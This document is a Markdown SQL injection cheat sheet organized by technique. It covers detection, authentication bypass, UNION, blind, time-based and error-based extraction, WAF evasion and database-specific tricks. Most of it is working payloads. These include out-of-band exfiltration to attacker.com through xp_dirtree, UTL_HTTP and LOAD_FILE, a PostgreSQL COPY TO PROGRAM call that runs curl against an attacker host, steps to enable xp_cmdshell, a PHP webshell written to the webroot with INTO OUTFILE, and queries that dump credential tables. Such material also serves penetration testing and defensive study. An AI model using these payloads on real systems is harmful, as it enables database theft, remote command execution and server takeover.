# 💉 SQLi Payloads — SQL Injection Arsenal

SQL injection payloads organized by technique — from basic detection to DB-specific blind exfiltration. Each explains the injection mechanism and when to use it. Adapt syntax to target database.

## Basic (Start Here)

1. **String breakout detection** — `' OR '1'='1` — If injecting into a WHERE clause string comparison, this makes the condition always true. See all rows instead of one = confirmed SQLi. Also test: `' OR '1'='1' --`, `" OR "1"="1`.

2. **Integer injection** — `1 OR 1=1` — No quotes needed for numeric parameters. If `/api/user?id=1` returns one user and `id=1 OR 1=1` returns all users, injection confirmed.

3. **Error-based detection** — `'` (single quote) — If the response returns a database error ("You have an error in your SQL syntax", "unterminated string"), the parameter is injectable. Note the DB type from the error message.

4. **Comment termination** — `admin'--` — The `--` comments out the rest of the query (password check). Logs in as admin without password if query is `WHERE user='[input]' AND pass='[input]'`. MySQL also uses `#`, MSSQL uses `--`.

5. **UNION-based column enumeration** — `' UNION SELECT NULL--`, `' UNION SELECT NULL,NULL--`, `' UNION SELECT NULL,NULL,NULL--` — increment NULLs until no error. The number of NULLs that works = number of columns in the original query. Then replace NULLs with data extraction.

6. **Stacked queries** — `'; DROP TABLE test--` — semicolon terminates first query, starts second. Not all DB drivers support stacked queries (PHP/MySQL PDO does not by default, MSSQL does). Test with benign query first: `'; SELECT 1--`.

## WAF Bypass

1. **Inline comments as whitespace** — `'/**/OR/**/1=1--` — MySQL inline comments `/**/` replace spaces. WAFs looking for `' OR ` (with spaces) miss this. Also: `'%09OR%091=1--` (tab characters).

2. **Case variation and concatenation** — `' oR 1=1--` — SQL keywords are case-insensitive. Also MySQL-specific: `' /*!50000OR*/ 1=1--` — version-based comment executes on MySQL 5.0+.

3. **Hex/char encoding** — Instead of `'admin'`, use `0x61646d696e` (MySQL hex) or `CHR(97)||CHR(100)||CHR(109)||CHR(105)||CHR(110)` (Oracle/PostgreSQL char concatenation). Bypasses string-matching WAFs.

4. **Alternative operators** — `' || '1' LIKE '1` instead of `OR`. `' && '1'='1` instead of `AND`. `' DIV 0` instead of `/ 0`. WAFs block common operators but miss alternatives.

5. **HTTP Parameter Pollution** — `?id=1&id=' OR 1=1--` — some backends concatenate duplicate params. WAF checks the first value (clean), app processes the combined or last value (malicious).

6. **Multiline payloads** — Split injection across multiple lines using `%0a` (newline): `'%0aOR%0a1=1--`. WAFs often evaluate single-line patterns.

7. **Scientific notation for numbers** — `0e1` = 0, `1e309` = infinity. `' OR 1e0=1e0--` bypasses WAFs checking for `1=1` pattern.

## Advanced

1. **Boolean blind — conditional responses** — `' AND (SELECT SUBSTRING(username,1,1) FROM users LIMIT 1)='a'--` — If response differs (200 vs 500, or different content length) when condition is true vs false, extract data character by character.

2. **Time-based blind** — MySQL: `' AND SLEEP(5)--`, PostgreSQL: `' AND pg_sleep(5)--`, MSSQL: `'; WAITFOR DELAY '0:0:5'--`, Oracle: `' AND DBMS_PIPE.RECEIVE_MESSAGE('a',5)=1--`. If response delays by 5 seconds, injection confirmed. Combine with conditionals: `' AND IF((SELECT SUBSTRING(user(),1,1))='r', SLEEP(5), 0)--`.

3. **Out-of-Band (OOB) exfiltration** — MSSQL: `'; EXEC master..xp_dirtree '\\attacker.com\share'--` (triggers DNS lookup). Oracle: `' UNION SELECT UTL_HTTP.REQUEST('http://attacker.com/'||(SELECT user FROM dual)) FROM dual--`. MySQL: `' UNION SELECT LOAD_FILE(CONCAT('\\\\',version(),'.attacker.com\\a'))--`. Data arrives as DNS/HTTP request.

4. **Second-order injection** — Input stored in database without sanitization, then used in a different query later. Register username: `admin'--`. When the app later runs `SELECT * FROM logs WHERE user='admin'--'`, the injection triggers. Harder to find, often in profile fields, address fields, or import features.

5. **JSON/XML injection in SQL** — Modern apps pass JSON to SQL queries: `{"name":"admin' OR 1=1--"}`. The JSON parser extracts the string, but if it's concatenated into SQL, the injection works. Test every JSON value field.

6. **PostgreSQL-specific: COPY and large objects** — `'; COPY (SELECT '') TO PROGRAM 'curl http://attacker.com/rce'--` — PostgreSQL superuser can execute OS commands via COPY TO PROGRAM. Large objects: `SELECT lo_import('/etc/passwd')` then read the OID.

7. **MSSQL-specific: xp_cmdshell** — `'; EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE; EXEC xp_cmdshell 'whoami'--` — enables and executes OS commands. Requires sa or sysadmin privileges. Check with `SELECT IS_SRVROLEMEMBER('sysadmin')`.

8. **MySQL-specific: INTO OUTFILE for webshell** — `' UNION SELECT '<?php system($_GET["c"]);?>' INTO OUTFILE '/var/www/html/shell.php'--` — writes file to webroot if MySQL user has FILE privilege and knows the web directory path. Check with `SELECT @@secure_file_priv`.



## Scenario-Based Payloads

### Scenario 1: Authentication Bypass
```
# Standard
' OR '1'='1
' OR 1=1-- -
' OR '1'='1'--
' OR 1=1#

# No space
'OR(1)=1--
'OR'1'='1

# User enumeration
admin' --
adm' OR '1'='1
admin' /*

# Parameter concatenation (HPP)
?username=admin&password=test' OR '1'='1
?username=admin'--&password=anything

# JSON-based auth bypass
{"username": "admin", "password": {"$ne": ""}}
{"$or": [{"username": "admin"}, {"password": "test"}]}
```

### Scenario 2: UNION-Based Extraction
```
# Determine column count
' ORDER BY 1--
' ORDER BY 2--
' ORDER BY 3--
' ORDER BY 4--  (error when too many)

# Column enumeration with NULLs
' UNION SELECT NULL--
' UNION SELECT NULL,NULL--
' UNION SELECT NULL,NULL,NULL--

# Find string columns (replace NULL with 'a')
' UNION SELECT 'a','a','a'--

# Extract database version
' UNION SELECT @@version,2,3--  (MySQL/MSSQL)
' UNION SELECT version(),2,3--   (PostgreSQL)
' UNION SELECT banner,2,3 FROM v$version--  (Oracle)

# Extract current user
' UNION SELECT user(),2,3--
' UNION SELECT current_user,2,3--
' UNION SELECT current_user(),2,3--

# Extract database name
' UNION SELECT database(),2,3--

# List tables
' UNION SELECT table_name,2,3 FROM information_schema.tables--

# List columns
' UNION SELECT column_name,2,3 FROM information_schema.columns WHERE table_name='users'--

# Dump credentials
' UNION SELECT username,password,3 FROM users--
' UNION SELECT concat(username,':',password),2,3 FROM users--

# All in one line (concatenation)
' UNION SELECT concat(table_name,':',column_name),2,3 FROM information_schema.columns--
```

### Scenario 3: Blind Boolean-Based
```
# Confirm with AND/OR comparison
' AND '1'='1  (should work normally)
' AND '1'='2  (should return different/empty)

' OR 1=1--  (shows all rows)
' OR 1=2--  (shows original rows only)

# Extract user char-by-char
' AND SUBSTRING((SELECT user()),1,1)='a'--
' AND SUBSTRING((SELECT user()),1,1)='r'--  (true if 'r')

# Conditional extraction
' AND (SELECT COUNT(*) FROM users)>0--  (true if users table exists)
' AND (SELECT COUNT(*) FROM users WHERE password LIKE 'a%')>0--

# Using ASCII value
' AND ASCII(SUBSTRING((SELECT user()),1,1))>64--
' AND ASCII(SUBSTRING((SELECT user()),1,1))<123--
' AND ASCII(SUBSTRING((SELECT user()),1,1))=114--
```

### Scenario 4: Time-Based Blind
```
# MySQL
' AND SLEEP(5)--
' AND IF((SELECT user() LIKE 'r%'), SLEEP(5), 0)--
' OR IF(1=1,SLEEP(5),0)--

# PostgreSQL
' AND pg_sleep(5)--
' AND CASE WHEN (SELECT user() LIKE 'r%') THEN pg_sleep(5) ELSE 0 END--

# MSSQL
'; WAITFOR DELAY '0:0:5'--
' IF (SELECT user)='dbo' WAITFOR DELAY '0:0:5'--

# Oracle
' AND DBMS_PIPE.RECEIVE_MESSAGE('a',5)=1--
' AND CASE WHEN (SELECT user FROM dual LIKE 'r%') THEN DBMS_PIPE.RECEIVE_MESSAGE('a',5) ELSE 0 END=1--

# SQLite
' AND randomblob(500000000)--  (heavy computation)
' AND LIKE('ABCDEFG',UPPER(HEX(RANDOMBLOB(50000000/2))))--
```

### Scenario 5: Error-Based Extraction
```
# MySQL (extract via error)
' AND extractvalue(1,concat(0x7e,(SELECT user())))--
' AND updatexml(1,concat(0x7e,(SELECT user())),1)--

# PostgreSQL (CAST error)
' AND CAST((SELECT user()) AS numeric)--

# MSSQL (convert error)
' AND convert(int, (SELECT user))--

# Oracle (ctxsys.drithsx)
' AND ctxsys.drithsx.sn(1,(SELECT user FROM dual))--
```

### Scenario 6: ORDER BY Injection
```
# Basic test
?sort=name&dir=ASC
?sort=name&dir=DESC

# Conditional sorting (boolean oracle)
?sort=(CASE+WHEN+(SELECT+user())+LIKE+'r%'+THEN+name+ELSE+id+END)&dir=ASC

# Error-based
?sort=name&dir=ASC,(CASE+WHEN+(SELECT+COUNT(*)+FROM+users)>0+THEN+SLEEP(5)+ELSE+0+END)--

# Stacked in ORDER BY
?sort=1;WAITFOR+DELAY+'0:0:5'--
```

### Scenario 7: Second-Order SQLi
```
# Step 1: Store payload in profile/username
Register with username: admin' OR '1'='1

# Step 2: Trigger the injection via admin report feature
If admin runs: "SELECT * FROM logs WHERE user='admin' OR '1'='1'"
-> All logs returned, proving second-order injection

# Stored payload examples
Username: '; DROP TABLE users--
Username: '; SELECT pg_sleep(5)--
Address line: ' OR '1'='1
Email (via SMTP injection): test@a.com' OR '1'='1
```

### Scenario 8: WAF/Filter Bypass Collection
```
# Bypass 'OR' filter with OR alternatives
' || 1=1--
' | 1=1--
' %26%26 1=1--  (URL-encoded &&)
' AND 1=1--

# Bypass 'UNION' filter
UN/**/ION SEL/**/ECT
UNION ALL SELECT
UNION DISTINCT SELECT
/*!50000UNION*/ /*!50000SELECT*/

# Bypass quote filter
0x61646d696e  (hex for 'admin')
CHAR(97)+CHAR(100)+CHAR(109)+CHAR(105)+CHAR(110)  (MSSQL)
CHR(97)||CHR(100)||CHR(109)||CHR(105)||CHR(110)  (Oracle)

# Bypass '1=1' filter
' OR 2=2--
' OR '1'='2'--  (if 1=2 is AND, try 1=1 with different syntax)
' OR '1' IN '1'--
' OR '1' LIKE '1'--
' OR 1 BETWEEN 0 AND 2--
' OR 1e0=1e0--  (scientific notation)
' OR 0x1=0x1--  (hex comparison)

# Bypass comment filter (#, --)
;%00  (null byte terminates query)
/*!
; SELECT 1; EXEC sp_cmdshell 'whoami'  (no stack comment needed in MSSQL)
```

### Database-Specific Quick Reference
```
# MySQL
Comment: --, #, /**/
String concat: CONCAT(), CONCAT_WS()
Version: @@version, VERSION()
Current user: user(), current_user()
DB name: DATABASE()
Sleep: SLEEP(5)
Read file: LOAD_FILE('/etc/passwd')
Write file: INTO OUTFILE '/var/www/shell.php'

# PostgreSQL
Comment: --, /* */
String concat: ||, CONCAT()
Version: VERSION()
Current user: current_user, current_user()
DB name: current_database()
Sleep: pg_sleep(5)
Cmd exec: COPY (SELECT '') TO PROGRAM 'whoami'

# MSSQL
Comment: --, /* */, ;%00
String concat: +
Version: @@version
Current user: SYSTEM_USER, USER_NAME()
DB name: DB_NAME()
Sleep: WAITFOR DELAY '0:0:5'
Cmd exec: xp_cmdshell 'whoami'

# Oracle
Comment: --, /* */
String concat: ||, CONCAT()
Version: banner FROM v$version
Current user: user FROM dual
DB name: sys_context('USERENV','DB_NAME')
Sleep: DBMS_PIPE.RECEIVE_MESSAGE('a',5)
```

## Detection Signatures

- **Error message fingerprints**: MySQL: `"You have an error in your SQL"`, PostgreSQL: `"ERROR: syntax error at or near"`, MSSQL: `"Unclosed quotation mark"`, Oracle: `"ORA-01756"`, SQLite: `"near "*": syntax error"`
- **Behavioral detection**: Add `' AND 1=1--` (should behave normally) and `' AND 1=2--` (should return empty/different). Different responses = boolean-based blind SQLi.
- **Input points to test**: Obviously URL params, but also: Cookie values, HTTP headers (X-Forwarded-For logged to DB), JSON body fields, XML attributes, file upload filenames, search/sort/filter parameters, forgot password email field.
- **WAF detection**: Send known-blocked payload `' OR 1=1--`. If you get 403/WAF page, you know protection exists. Then apply bypass techniques above.
